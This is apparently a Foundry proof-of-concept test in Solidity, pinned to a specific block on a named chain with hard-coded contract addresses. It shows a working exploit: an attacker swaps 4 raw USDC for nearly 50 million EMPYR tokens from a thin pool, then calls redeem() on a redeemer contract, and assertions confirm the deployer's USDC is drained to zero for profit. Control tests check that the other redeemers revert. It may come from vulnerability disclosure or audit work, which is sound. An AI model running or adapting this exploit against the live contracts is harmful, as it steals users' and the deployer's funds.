// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20F {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
}
interface IPairF {
    function getReserves() external view returns (uint112,uint112,uint32);
    function swap(uint256,uint256,address,bytes calldata) external;
}

contract FreshPinPoC is Test {
    uint256 constant PIN = 231435955;
    address constant ATTACKER = address(0xA11CE);
    address constant USDC = 0xB12BFcA5A55806AaF64E99521918A4bf0fC40802;
    address constant DEPLOYER = 0xD6b8CB253FD756c9f8570b07867968E336d39619;
    address constant RD4 = 0x134DADF075cB331f22934D318D5D463C9c0Fb932;
    address constant RD3 = 0xE3dEcE49F7474234F8a6F87cF12DC90676Bd536C;
    address constant RD1 = 0xf1f5F2292dE7D51Ce0a3a9Ac1C116E53B07a1Ecc;
    address constant RD2 = 0xcA1789B31CdF4536c49E5c82963236387c5D7488;
    address constant EMPYR = 0xE9F226a228Eb58d408FdB94c3ED5A18AF6968fE1;
    address constant TLP = 0x6e46c69FE35eF5BB78D7f35d92645C74245a6567;

    function setUp() public {
        require(block.number == PIN, "wrong pin");
    }

    function _swapMath(uint256 amountOut) internal view returns (uint256) {
        (uint112 r0, uint112 r1,) = IPairF(TLP).getReserves();
        return (uint256(r0) * amountOut * 1000) / ((uint256(r1) - amountOut) * 997) + 1;
    }

    function test_fresh_exploit_max() public {
        assertEq(block.chainid, 1313161554, "chainid");
        (uint112 r0, uint112 r1,) = IPairF(TLP).getReserves();
        emit log_named_uint("pin_block", block.number);
        emit log_named_uint("usdc_reserve_raw", r0);
        emit log_named_uint("empyr_reserve_raw", r1);
        emit log_named_uint("deployer_usdc_before", IERC20F(USDC).balanceOf(DEPLOYER));
        emit log_named_uint("allowance_before", IERC20F(USDC).allowance(DEPLOYER, RD4));
        emit log_named_uint("rd4_slot4", uint256(vm.load(RD4, bytes32(uint256(4)))));
        emit log_named_uint("min_usdc_in_for_49979921", _swapMath(49_979_921));
        assertEq(_swapMath(49_979_921), 4, "exact-out max uses 4 raw USDC");

        deal(USDC, ATTACKER, 4);
        uint256 startUsdc = IERC20F(USDC).balanceOf(ATTACKER);
        uint256 depBefore = IERC20F(USDC).balanceOf(DEPLOYER);
        uint256 lockedBefore = IERC20F(USDC).balanceOf(EMPYR);
        uint256 g = gasleft();
        vm.startPrank(ATTACKER);
        IERC20F(USDC).transfer(TLP, 4);
        IPairF(TLP).swap(0, 49_979_921, ATTACKER, "");
        uint256 empyrGot = IERC20F(EMPYR).balanceOf(ATTACKER);
        IERC20F(EMPYR).approve(RD4, type(uint256).max);
        (bool ok,) = RD4.call(abi.encodeWithSignature("redeem()"));
        vm.stopPrank();
        uint256 gasUsed = g - gasleft();
        require(ok, "redeem failed");
        uint256 endUsdc = IERC20F(USDC).balanceOf(ATTACKER);
        uint256 depAfter = IERC20F(USDC).balanceOf(DEPLOYER);
        emit log_named_uint("empyr_bought_raw", empyrGot);
        emit log_named_uint("attacker_start_usdc_raw", startUsdc);
        emit log_named_uint("attacker_end_usdc_raw", endUsdc);
        emit log_named_uint("attacker_profit_before_gas_raw", endUsdc - startUsdc);
        emit log_named_uint("deployer_usdc_after", depAfter);
        emit log_named_uint("poc_internal_gas_used", gasUsed);
        emit log_named_uint("estimated_4tx_gas", gasUsed + 4 * 21000);
        emit log_named_uint("locked_usdc_unchanged", IERC20F(USDC).balanceOf(EMPYR));
        assertEq(empyrGot, 49_979_921, "EMPYR bought");
        assertEq(endUsdc - startUsdc, 69_974, "gross profit 69974 raw");
        assertEq(depBefore - depAfter, 69_978, "deployer drained to 0");
        assertEq(IERC20F(USDC).balanceOf(EMPYR), lockedBefore, "locked 915 USDC untouched");
    }

    function test_negative_controls() public {
        vm.startPrank(ATTACKER);
        deal(EMPYR, ATTACKER, 1000);
        IERC20F(EMPYR).approve(RD1, type(uint256).max);
        IERC20F(EMPYR).approve(RD2, type(uint256).max);
        IERC20F(EMPYR).approve(RD3, type(uint256).max);
        vm.stopPrank();
        vm.prank(ATTACKER); vm.expectRevert(); RD1.call(abi.encodeWithSignature("redeem()"));
        vm.prank(ATTACKER); vm.expectRevert(); RD2.call(abi.encodeWithSignature("redeem()"));
        vm.prank(ATTACKER); vm.expectRevert(); RD3.call(abi.encodeWithSignature("redeem()"));
        emit log_named_string("controls", "RD1/RD2 disabled and RD3 zero-burn all revert");
    }

    function test_overcap_reverts() public {
        deal(USDC, ATTACKER, 10);
        vm.startPrank(ATTACKER);
        IERC20F(USDC).transfer(TLP, 4);
        IPairF(TLP).swap(0, 49_979_922, ATTACKER, "");
        IERC20F(EMPYR).approve(RD4, type(uint256).max);
        vm.stopPrank();
        vm.prank(ATTACKER); vm.expectRevert();
        RD4.call(abi.encodeWithSignature("redeem()"));
        emit log_named_string("overcap_control", "49,979,922 EMPYR redeem reverts (payout 69,979 > balance 69,978)");
    }
}
